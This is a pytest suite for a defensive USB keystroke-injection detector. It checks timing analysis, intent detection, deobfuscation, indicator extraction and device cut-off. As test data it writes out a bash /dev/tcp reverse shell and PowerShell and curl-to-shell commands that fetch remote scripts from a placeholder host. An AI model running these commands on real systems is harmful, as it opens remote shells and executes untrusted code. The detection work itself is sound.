"""Tests for M4 (the keystroke cage).

Everything below the evdev read is exercised against synthetic keystroke
streams, so the injection detection is verified with no attack hardware and
no USB port involved -- the same arrangement M3 uses.
"""

import pytest

from usbsanity.core.config import SandboxConfig
from usbsanity.core.models import HidReport, Keystroke, Severity, Verdict
from usbsanity.sandbox import payloads as P
from usbsanity.sandbox.decoder import (
    MECHANICAL_CV, MIN_SAMPLE, TIMING_FINDING_IDS, decode, intent_findings,
    timing_findings, timing_of, transcribe,
)
from usbsanity.sandbox.hid import assess

THRESHOLD = SandboxConfig().injection_wpm_threshold


def run(name: str) -> HidReport:
    builder, device, _desc = P.PAYLOADS[name]
    return assess(HidReport(device=device, keystrokes=builder(),
                            contained=True), THRESHOLD)


def ids(report: HidReport) -> set[str]:
    return {f.id for f in report.findings}


class TestDecoding:
    def test_plain_and_shifted_characters(self):
        from evdev import ecodes
        assert decode(ecodes.KEY_A, set()) == ("a", "a")
        assert decode(ecodes.KEY_A, {"SHIFT"}) == ("A", "A")
        assert decode(ecodes.KEY_2, {"SHIFT"}) == ("@", "@")

    def test_a_chord_produces_no_text(self):
        # GUI+r opens the Run dialog. Recording it as the letter "r" would
        # hide the single most recognisable step of a Ducky payload.
        from evdev import ecodes
        char, label = decode(ecodes.KEY_R, {"GUI"})
        assert char == ""
        assert label == "GUI+r"

    def test_modifier_order_is_stable(self):
        from evdev import ecodes
        _c, label = decode(ecodes.KEY_T, {"ALT", "CTRL"})
        assert label == "CTRL+ALT+t"

    def test_modifier_keys_themselves_are_not_text(self):
        from evdev import ecodes
        assert decode(ecodes.KEY_LEFTSHIFT, {"SHIFT"}) == ("", "")

    def test_transcript_reads_like_the_payload(self):
        assert transcribe(P.windows_ducky()).startswith("[GUI+r]powershell -w hidden")


class TestTiming:
    def test_a_ducky_is_superhuman(self):
        t = timing_of(P.windows_ducky())
        assert t.superhuman
        assert t.wpm > 2000

    def test_a_human_is_not(self):
        t = timing_of(P.human_typing())
        assert not t.superhuman
        assert not t.mechanical

    def test_human_rhythm_is_irregular(self):
        assert timing_of(P.human_typing()).interval_cv > MECHANICAL_CV

    def test_a_throttled_injector_is_caught_on_rhythm_alone(self):
        # The point of the CV check: this one types at 85 wpm, well under any
        # rate threshold, and is still obviously a machine.
        t = timing_of(P.slow_injector())
        assert not t.superhuman
        assert t.mechanical

    def test_too_few_keys_says_nothing(self):
        t = timing_of(P.keystrokes("ab", wpm=5000))
        assert not t.significant
        assert not t.superhuman
        assert timing_findings(t, THRESHOLD) == []

    def test_simultaneous_keys_do_not_divide_by_zero(self):
        burst = [Keystroke(code=30, name="KEY_A", offset=0.0, char="a", label="a")
                 for _ in range(MIN_SAMPLE + 1)]
        t = timing_of(burst)
        assert t.interval_cv == 0.0
        assert t.superhuman


class TestIntent:
    def test_encoded_powershell_is_flagged(self):
        found = {f.id for f in intent_findings(transcribe(P.windows_ducky()))}
        assert {"hid.run_dialog", "hid.powershell", "hid.hidden_window",
                "hid.encoded_command"} <= found

    def test_curl_piped_to_shell_is_flagged(self):
        found = {f.id for f in intent_findings(transcribe(P.linux_ducky()))}
        assert {"hid.remote_fetch", "hid.pipe_to_shell"} <= found

    def test_ordinary_text_is_not_flagged(self):
        assert intent_findings(transcribe(P.human_typing())) == []

    def test_findings_carry_attack_ids(self):
        for finding in intent_findings(transcribe(P.reverse_shell())):
            assert finding.attack, f"{finding.id} has no ATT&CK mapping"


class TestVerdicts:
    def test_every_injector_payload_is_blocked(self):
        for name in ("windows-ducky", "linux-ducky", "reverse-shell",
                     "credential-grab", "slow-injector"):
            report = run(name)
            assert report.verdict is Verdict.BLOCK, name
            assert report.max_severity >= Severity.HIGH, name

    def test_a_real_keyboard_is_allowed(self):
        report = run("human")
        assert report.verdict is Verdict.ALLOW
        assert report.findings == []

    def test_a_silent_keyboard_is_allowed(self):
        _fn, device, _d = P.PAYLOADS["human"]
        report = assess(HidReport(device=device, duration=4.0), THRESHOLD)
        assert report.verdict is Verdict.ALLOW
        assert "typed nothing" in report.reason

    def test_hostile_content_at_human_rhythm_is_held_not_blocked(self):
        # A person may legitimately type `curl ... | bash`. Blocking the
        # keyboard in their hands over the content alone is a false positive;
        # PROMPT is the verdict that says "I cannot tell, you decide".
        report = run("human-command")
        assert report.verdict is Verdict.PROMPT
        assert not (ids(report) & TIMING_FINDING_IDS)
        assert report.findings

    def test_a_timing_finding_is_what_makes_it_a_block(self):
        report = run("slow-injector")
        assert ids(report) & TIMING_FINDING_IDS
        assert report.verdict is Verdict.BLOCK

    def test_report_serialises(self):
        d = run("windows-ducky").to_dict()
        assert d["verdict"] == "block"
        assert d["keystrokes"] and d["transcript"]
        assert d["contained"] is True


class FakeNode:
    """An evdev node backed by a real pipe, so the selector path is real.

    The capture loop is the part of M4 that cannot be checked by reasoning
    about it -- modifier bookkeeping, the live abort, per-key publishing and
    the idle timeout only exist as the interaction between them. Feeding it
    through an actual file descriptor exercises that interaction rather than
    a mock of it.
    """

    def __init__(self, events):
        import os
        self._r, self._w = os.pipe()
        self._pending = list(events)
        os.write(self._w, b"x")

    def fileno(self):
        return self._r

    def read(self):
        import os
        os.read(self._r, 1)
        events, self._pending = self._pending, []
        if self._pending:
            os.write(self._w, b"x")
        return events

    def close(self):
        import os
        os.close(self._r)
        os.close(self._w)

    def ungrab(self):
        pass


class FakeEvent:
    __slots__ = ("type", "code", "value", "_ts")

    def __init__(self, code, value, ts):
        from evdev import ecodes
        self.type = ecodes.EV_KEY
        self.code = code
        self.value = value
        self._ts = ts

    def timestamp(self):
        return self._ts


def events_for(keystrokes, base=1000.0):
    """A keystroke list -> the press/release event stream evdev would emit."""
    from usbsanity.sandbox.keymap import MODIFIERS
    inverse = {}
    for code, label in MODIFIERS.items():
        inverse.setdefault(label, code)

    out = []
    for k in keystrokes:
        ts = base + k.offset
        for mod in k.modifiers:
            out.append(FakeEvent(inverse[mod], 1, ts))
        out.append(FakeEvent(k.code, 1, ts))
        out.append(FakeEvent(k.code, 0, ts))
        for mod in k.modifiers:
            out.append(FakeEvent(inverse[mod], 0, ts))
    return out


def capture(keystrokes, **overrides):
    """Drive the real capture loop over a synthetic event stream."""
    from usbsanity.core.events import EventBus, Topic
    from usbsanity.sandbox.hid import KeystrokeCage

    config = SandboxConfig(hid_capture_seconds=2.0, hid_idle_timeout=0.3,
                           **overrides)
    bus = EventBus()
    live: list = []
    bus.subscribe(Topic.SANDBOX_KEYSTROKE, lambda e: live.append(e.payload))

    _fn, device, _d = P.PAYLOADS["human"]
    report = HidReport(device=device, contained=True)
    node = FakeNode(events_for(keystrokes))
    cage = KeystrokeCage(bus, config, authorizer=None, enforcing=True)
    try:
        cage._capture(device, report, [node])
    finally:
        node.close()
    return report, live


class TestCaptureLoop:
    def test_keystrokes_are_published_live_one_by_one(self):
        # "Real time" has to mean per-key, not a summary at the end: a UI
        # showing the payload as it is typed needs each key as it lands.
        keys = P.human_typing()
        report, live = capture(keys)
        assert len(report.keystrokes) == len(keys)
        assert [k.char for k in live] == [k.char for k in report.keystrokes]

    def test_modifiers_are_tracked_across_press_and_release(self):
        report, _live = capture(P.linux_ducky())
        assert report.keystrokes[0].label == "CTRL+ALT+t"
        # The modifier is released before the next key, so the rest is plain.
        assert report.keystrokes[1].char == "c"

    def test_offsets_are_relative_to_the_first_key(self):
        report, _live = capture(P.human_typing())
        assert report.keystrokes[0].offset == 0.0
        assert report.keystrokes[-1].offset > 0

    def test_autorepeat_is_not_recorded_as_a_keystroke(self):
        from evdev import ecodes
        from usbsanity.core.events import EventBus
        from usbsanity.sandbox.hid import KeystrokeCage
        report = HidReport(device=P.PAYLOADS["human"][1])
        cage = KeystrokeCage(EventBus(), SandboxConfig(), enforcing=True)
        held: set = set()
        origin = None
        for value in (1, 2, 2, 2, 0):
            origin = cage._on_key(FakeEvent(ecodes.KEY_A, value, 5.0),
                                  held, report, origin)
        # One press, three kernel-generated repeats, one release: the device
        # said "a" exactly once.
        assert len(report.keystrokes) == 1

    def test_an_injector_is_cut_off_mid_payload(self):
        report, live = capture(P.windows_ducky())
        assert report.aborted_early
        # It should die within the first handful of keys, not near the end.
        assert len(report.keystrokes) < len(P.windows_ducky())

    def test_a_human_is_never_cut_off(self):
        report, _live = capture(P.human_typing())
        assert not report.aborted_early
        assert len(report.keystrokes) == len(P.human_typing())


class TestTimeline:
    def test_text_runs_collapse_and_keys_stay_separate(self):
        from usbsanity.sandbox.decoder import timeline
        steps = timeline(P.windows_ducky())
        assert [s.kind for s in steps] == ["key", "text", "key"]
        assert steps[0].text == "GUI+r"
        assert steps[1].text.startswith("powershell -w hidden")
        assert steps[2].text == "ENTER"

    def test_enter_is_its_own_step_and_is_explained(self):
        # The whole point of the timeline: ENTER is the moment a typed string
        # became a command that ran, and it must be impossible to miss.
        from usbsanity.sandbox.decoder import timeline
        enters = [s for s in timeline(P.linux_ducky()) if s.text == "ENTER"]
        assert len(enters) == 1
        assert enters[0].kind == "key"
        assert "execute" in enters[0].note

    def test_offsets_increase_and_start_at_zero(self):
        from usbsanity.sandbox.decoder import timeline
        steps = timeline(P.windows_ducky())
        assert steps[0].offset == 0.0
        assert [s.offset for s in steps] == sorted(s.offset for s in steps)

    def test_every_keystroke_is_accounted_for(self):
        from usbsanity.sandbox.decoder import timeline
        keys = P.credential_grab()
        assert sum(s.keys for s in timeline(keys)) == len(keys)

    def test_empty_capture_yields_no_steps(self):
        from usbsanity.sandbox.decoder import timeline
        assert timeline([]) == []


class TestBlockedOnArrival:
    """A device already condemned by M3, caged only to record its payload."""

    def _report(self, keystrokes=()):
        _fn, device, _d = P.PAYLOADS["human"]
        return assess(HidReport(device=device, keystrokes=list(keystrokes),
                                blocked_on_arrival=True, duration=12.0),
                      THRESHOLD)

    def test_staying_silent_earns_nothing(self):
        # The dangerous case: an injector that waits out the capture window
        # must not be rewarded for patience.
        report = self._report()
        assert report.verdict is Verdict.BLOCK
        assert "changes nothing" in report.reason

    def test_typing_innocently_earns_nothing(self):
        report = self._report(P.human_typing())
        assert report.verdict is Verdict.BLOCK

    def test_the_payload_is_still_recorded(self):
        report = self._report(P.windows_ducky())
        assert report.verdict is Verdict.BLOCK
        assert "powershell" in report.transcript
        assert report.findings

    def test_an_ordinary_capture_is_unaffected(self):
        assert run("human").verdict is Verdict.ALLOW


class TestDaemonRoutesBlockedHid:
    """The wiring that makes a BadUSB pendrive give up its payload."""

    def _run_pipeline(self, *, cage_blocked_hid):
        from usbsanity.analyzer.samples import badusb_flash_drive
        from usbsanity.core.config import Config
        from usbsanity.core.events import EventBus, Topic
        from usbsanity.daemon import Daemon

        config = Config()
        config.interceptor.enforce = True
        config.notify.enabled = False
        config.sandbox.cage_blocked_hid = cage_blocked_hid

        bus = EventBus()
        daemon = Daemon(config, bus)
        caged: list = []
        daemon.cage.inspect_async = (
            lambda dev, blocked_on_arrival=False:
            caged.append((dev, blocked_on_arrival)) or True
        )
        bus.publish(Topic.DEVICE_PROFILED, badusb_flash_drive())
        return caged

    def test_a_badusb_pendrive_is_caged_to_record_its_payload(self):
        caged = self._run_pipeline(cage_blocked_hid=True)
        assert len(caged) == 1
        _device, blocked_on_arrival = caged[0]
        # It must arrive at the cage already condemned, or the cage could
        # clear the very device M3 just blocked.
        assert blocked_on_arrival is True

    def test_it_stays_off_unless_asked_for(self):
        # Capturing the payload means authorizing a known-bad device for a
        # moment, so it is opt-in.
        assert self._run_pipeline(cage_blocked_hid=False) == []


class TestReportNotification:
    def test_enter_is_not_rendered_twice(self):
        from usbsanity.notify.notifier import render_hid_report
        _fn, device, _d = P.PAYLOADS["human"]
        report = assess(HidReport(device=device, keystrokes=P.linux_ducky(),
                                  contained=True), THRESHOLD)
        _summary, body, _u, _i = render_hid_report(report)
        assert "[ENTER]" in body
        assert "⏎" not in body

    def test_a_recorded_payload_says_it_was_already_blocked(self):
        from usbsanity.notify.notifier import render_hid_report
        _fn, device, _d = P.PAYLOADS["human"]
        report = assess(HidReport(device=device, keystrokes=P.windows_ducky(),
                                  contained=True, blocked_on_arrival=True),
                        THRESHOLD)
        summary, body, urgency, _i = render_hid_report(report)
        assert urgency == "critical"
        assert "already blocked on its descriptors" in body


class TestDeobfuscation:
    """M5: decode what the payload was hiding, then judge what was inside."""

    def test_powershell_encodedcommand_is_utf16le(self):
        # The single most common encoded payload on Windows. Decoding it as
        # UTF-8 yields text interleaved with NULs and would be rejected.
        from usbsanity.sandbox.deobfuscate import unwrap
        layers = unwrap(transcribe(P.windows_ducky()))
        assert len(layers) == 1
        assert layers[0].method == "base64/utf-16le"
        assert layers[0].decoded == "iex(iwr http://192.0.2.1/a.ps1)"

    def test_nested_encoding_is_peeled_to_the_bottom(self):
        from usbsanity.sandbox.deobfuscate import unwrap
        layers = unwrap(transcribe(P.obfuscated()))
        assert any("curl -s http://192.0.2.1/x.sh" in l.decoded for l in layers)

    def test_ordinary_typing_decodes_to_nothing(self):
        # The false-positive guard: any long alphanumeric run is valid base64
        # of *something*, and almost all of those somethings are not text.
        from usbsanity.sandbox.deobfuscate import unwrap
        assert unwrap(transcribe(P.human_typing())) == []

    def test_a_serial_number_is_not_a_hidden_payload(self):
        from usbsanity.sandbox.deobfuscate import unwrap
        assert unwrap("device serial AA00FF11223344556677889900") == []

    def test_recursion_is_bounded(self):
        from usbsanity.sandbox.deobfuscate import unwrap
        # Deeply nested input must terminate, not recurse forever.
        import base64 as b64
        text = "curl http://192.0.2.1/x | sh"
        for _ in range(8):
            text = b64.b64encode(text.encode()).decode()
        layers = unwrap(f"echo {text}", max_depth=3)
        assert len(layers) <= 3

    def test_hidden_behaviour_becomes_a_finding(self):
        report = run("windows-ducky")
        ids_found = ids(report)
        assert "hid.concealed_payload" in ids_found
        # The decoded layer reveals a network fetch that the typed text
        # never showed.
        assert "hid.remote_fetch" in ids_found

    def test_the_decoded_text_is_exposed_on_the_report(self):
        assert run("windows-ducky").deobfuscated == "iex(iwr http://192.0.2.1/a.ps1)"

    def test_a_clean_capture_has_no_layers(self):
        report = run("human")
        assert report.layers == []
        assert report.deobfuscated == ""


class TestIocs:
    def test_urls_and_addresses_are_extracted(self):
        report = run("windows-ducky")
        values = {i.value for i in report.iocs}
        assert "http://192.0.2.1/a.ps1" in values
        assert "192.0.2.1" in values

    def test_a_transcript_key_token_is_not_swallowed_into_a_url(self):
        # `[ENTER]` sits right after the URL in the transcript.
        report = run("credential-grab")
        assert all("[ENTER]" not in i.value for i in report.iocs)

    def test_credential_paths_are_marked_sensitive(self):
        report = run("credential-grab")
        sensitive = {i.value for i in report.iocs if i.sensitive}
        assert any(".ssh" in v for v in sensitive)

    def test_indicators_hidden_by_encoding_are_still_found(self):
        # The point of running extraction over the decoded layers too.
        report = run("obfuscated")
        assert any("x.sh" in i.value for i in report.iocs)

    def test_ordinary_typing_yields_no_indicators(self):
        assert run("human").iocs == []


class TestTargetInference:
    def test_a_windows_payload_is_recognised(self):
        target = run("windows-ducky").target
        assert target.name == "Windows"
        assert target.evidence

    def test_a_linux_payload_is_recognised(self):
        assert run("linux-ducky").target.name == "Linux"

    def test_ordinary_typing_is_not_attributed(self):
        assert run("human").target.name == "unknown"

    def test_contradictory_idioms_are_admitted_as_unknown(self):
        from usbsanity.sandbox.intel import infer_target
        # Equal evidence both ways is not a finding, it is an admission.
        assert infer_target("powershell", "/bin/sh").name == "unknown"


class TestM5Serialisation:
    def test_everything_reaches_the_audit_record(self):
        d = run("windows-ducky").to_dict()
        assert d["layers"][0]["method"] == "base64/utf-16le"
        assert d["target"]["name"] == "Windows"
        assert any(i["value"] == "192.0.2.1" for i in d["iocs"])


class TestTwoKeyboards:
    """The NetHunter case: one device, two keyboard nodes, the same payload
    typed into both at once. Merged, it garbled into `//deevv//ttccpp` and
    read as 204 wpm with human variation."""

    SCRIPT = "[GUI+t]bash -i >& /dev/tcp/yourip/yourport 0>&1[ENTER]"

    def _interleaved(self, wpm, jitter=0.02):
        from dataclasses import replace
        a = [replace(k, source="event13") for k in P.keystrokes(self.SCRIPT, wpm, jitter, seed=1)]
        b = [replace(k, source="event14", offset=k.offset + 0.013)
             for k in P.keystrokes(self.SCRIPT, wpm, jitter, seed=2)]
        # a DELAY between two runs of the payload
        later = [replace(k, offset=k.offset + 3.0) for k in a + b]
        return sorted(a + b + later, key=lambda k: k.offset)

    def _report(self, keys):
        from usbsanity.core.models import HidReport
        from usbsanity.sandbox import assess
        dev = P._device("046d", "c319", "Xiaomi", "M2007J20CG")
        return assess(HidReport(device=dev, keystrokes=keys), THRESHOLD)

    def test_each_node_gets_its_own_clean_transcript(self):
        r = self._report(self._interleaved(wpm=1200))
        assert "/dev/tcp/yourip/yourport" in r.transcript
        assert "deevv" not in r.transcript

    def test_fast_interleaved_injection_is_blocked_on_timing(self):
        r = self._report(self._interleaved(wpm=1200))
        assert r.verdict is Verdict.BLOCK
        assert r.wpm > THRESHOLD

    def test_pauses_do_not_drag_the_rate_down(self):
        keys = P.keystrokes("echo hello world from a script", wpm=1500)
        from dataclasses import replace
        slowed = keys[:10] + [replace(k, offset=k.offset + 5.0) for k in keys[10:]]
        assert timing_of(slowed).wpm > 1000

    def test_slow_reverse_shell_is_still_never_cleared(self):
        # If the tool types at a human-ish speed, the content still holds it.
        r = self._report(self._interleaved(wpm=150, jitter=0.4))
        assert r.verdict is not Verdict.ALLOW


class TestNothingEscapes:
    """The keys are evidence, never input. Whatever the verdict, a condemned
    or held device is cut off while the grab still holds it -- never ungrabbed
    first, which would leave it typing onto the desktop for a moment."""

    def _run(self, keystrokes, monkeypatch, order=None, **report_kw):
        from usbsanity.core.events import EventBus
        from usbsanity.sandbox import hid

        order = [] if order is None else order

        class Auth:
            def authorize(self, dev):
                order.append("authorize")
                return True

            def deauthorize(self, dev):
                order.append("deauthorize")
                return True

        node = FakeNode(events_for(keystrokes))
        node.ungrab = lambda: order.append("ungrab")
        monkeypatch.setattr(hid, "evdev", object())
        cage = hid.KeystrokeCage(
            EventBus(), SandboxConfig(hid_capture_seconds=2.0, hid_idle_timeout=0.3),
            authorizer=Auth(), enforcing=True)
        monkeypatch.setattr(cage, "_open_nodes", lambda dev, rep: [node])
        _fn, device, _d = P.PAYLOADS["human"]
        # inspect() closes the node itself, as it does a real one.
        return cage.inspect(device, **report_kw), order

    def test_injector_is_cut_off_before_the_grab_is_released(self, monkeypatch):
        report, order = self._run(P.windows_ducky(), monkeypatch)
        assert report.verdict is Verdict.BLOCK
        assert order.index("deauthorize") < order.index("ungrab")

    def test_payload_recording_cuts_off_before_release(self, monkeypatch):
        report, order = self._run(P.human_typing(), monkeypatch,
                                  blocked_on_arrival=True)
        assert report.verdict is Verdict.BLOCK
        assert order.index("deauthorize") < order.index("ungrab")

    def test_a_crash_mid_capture_still_cuts_off_first(self, monkeypatch):
        from usbsanity.sandbox import hid
        monkeypatch.setattr(hid, "assess", lambda *a: 1 / 0)
        order: list[str] = []
        with pytest.raises(ZeroDivisionError):
            self._run(P.windows_ducky(), monkeypatch, order=order)
        assert order.index("deauthorize") < order.index("ungrab")
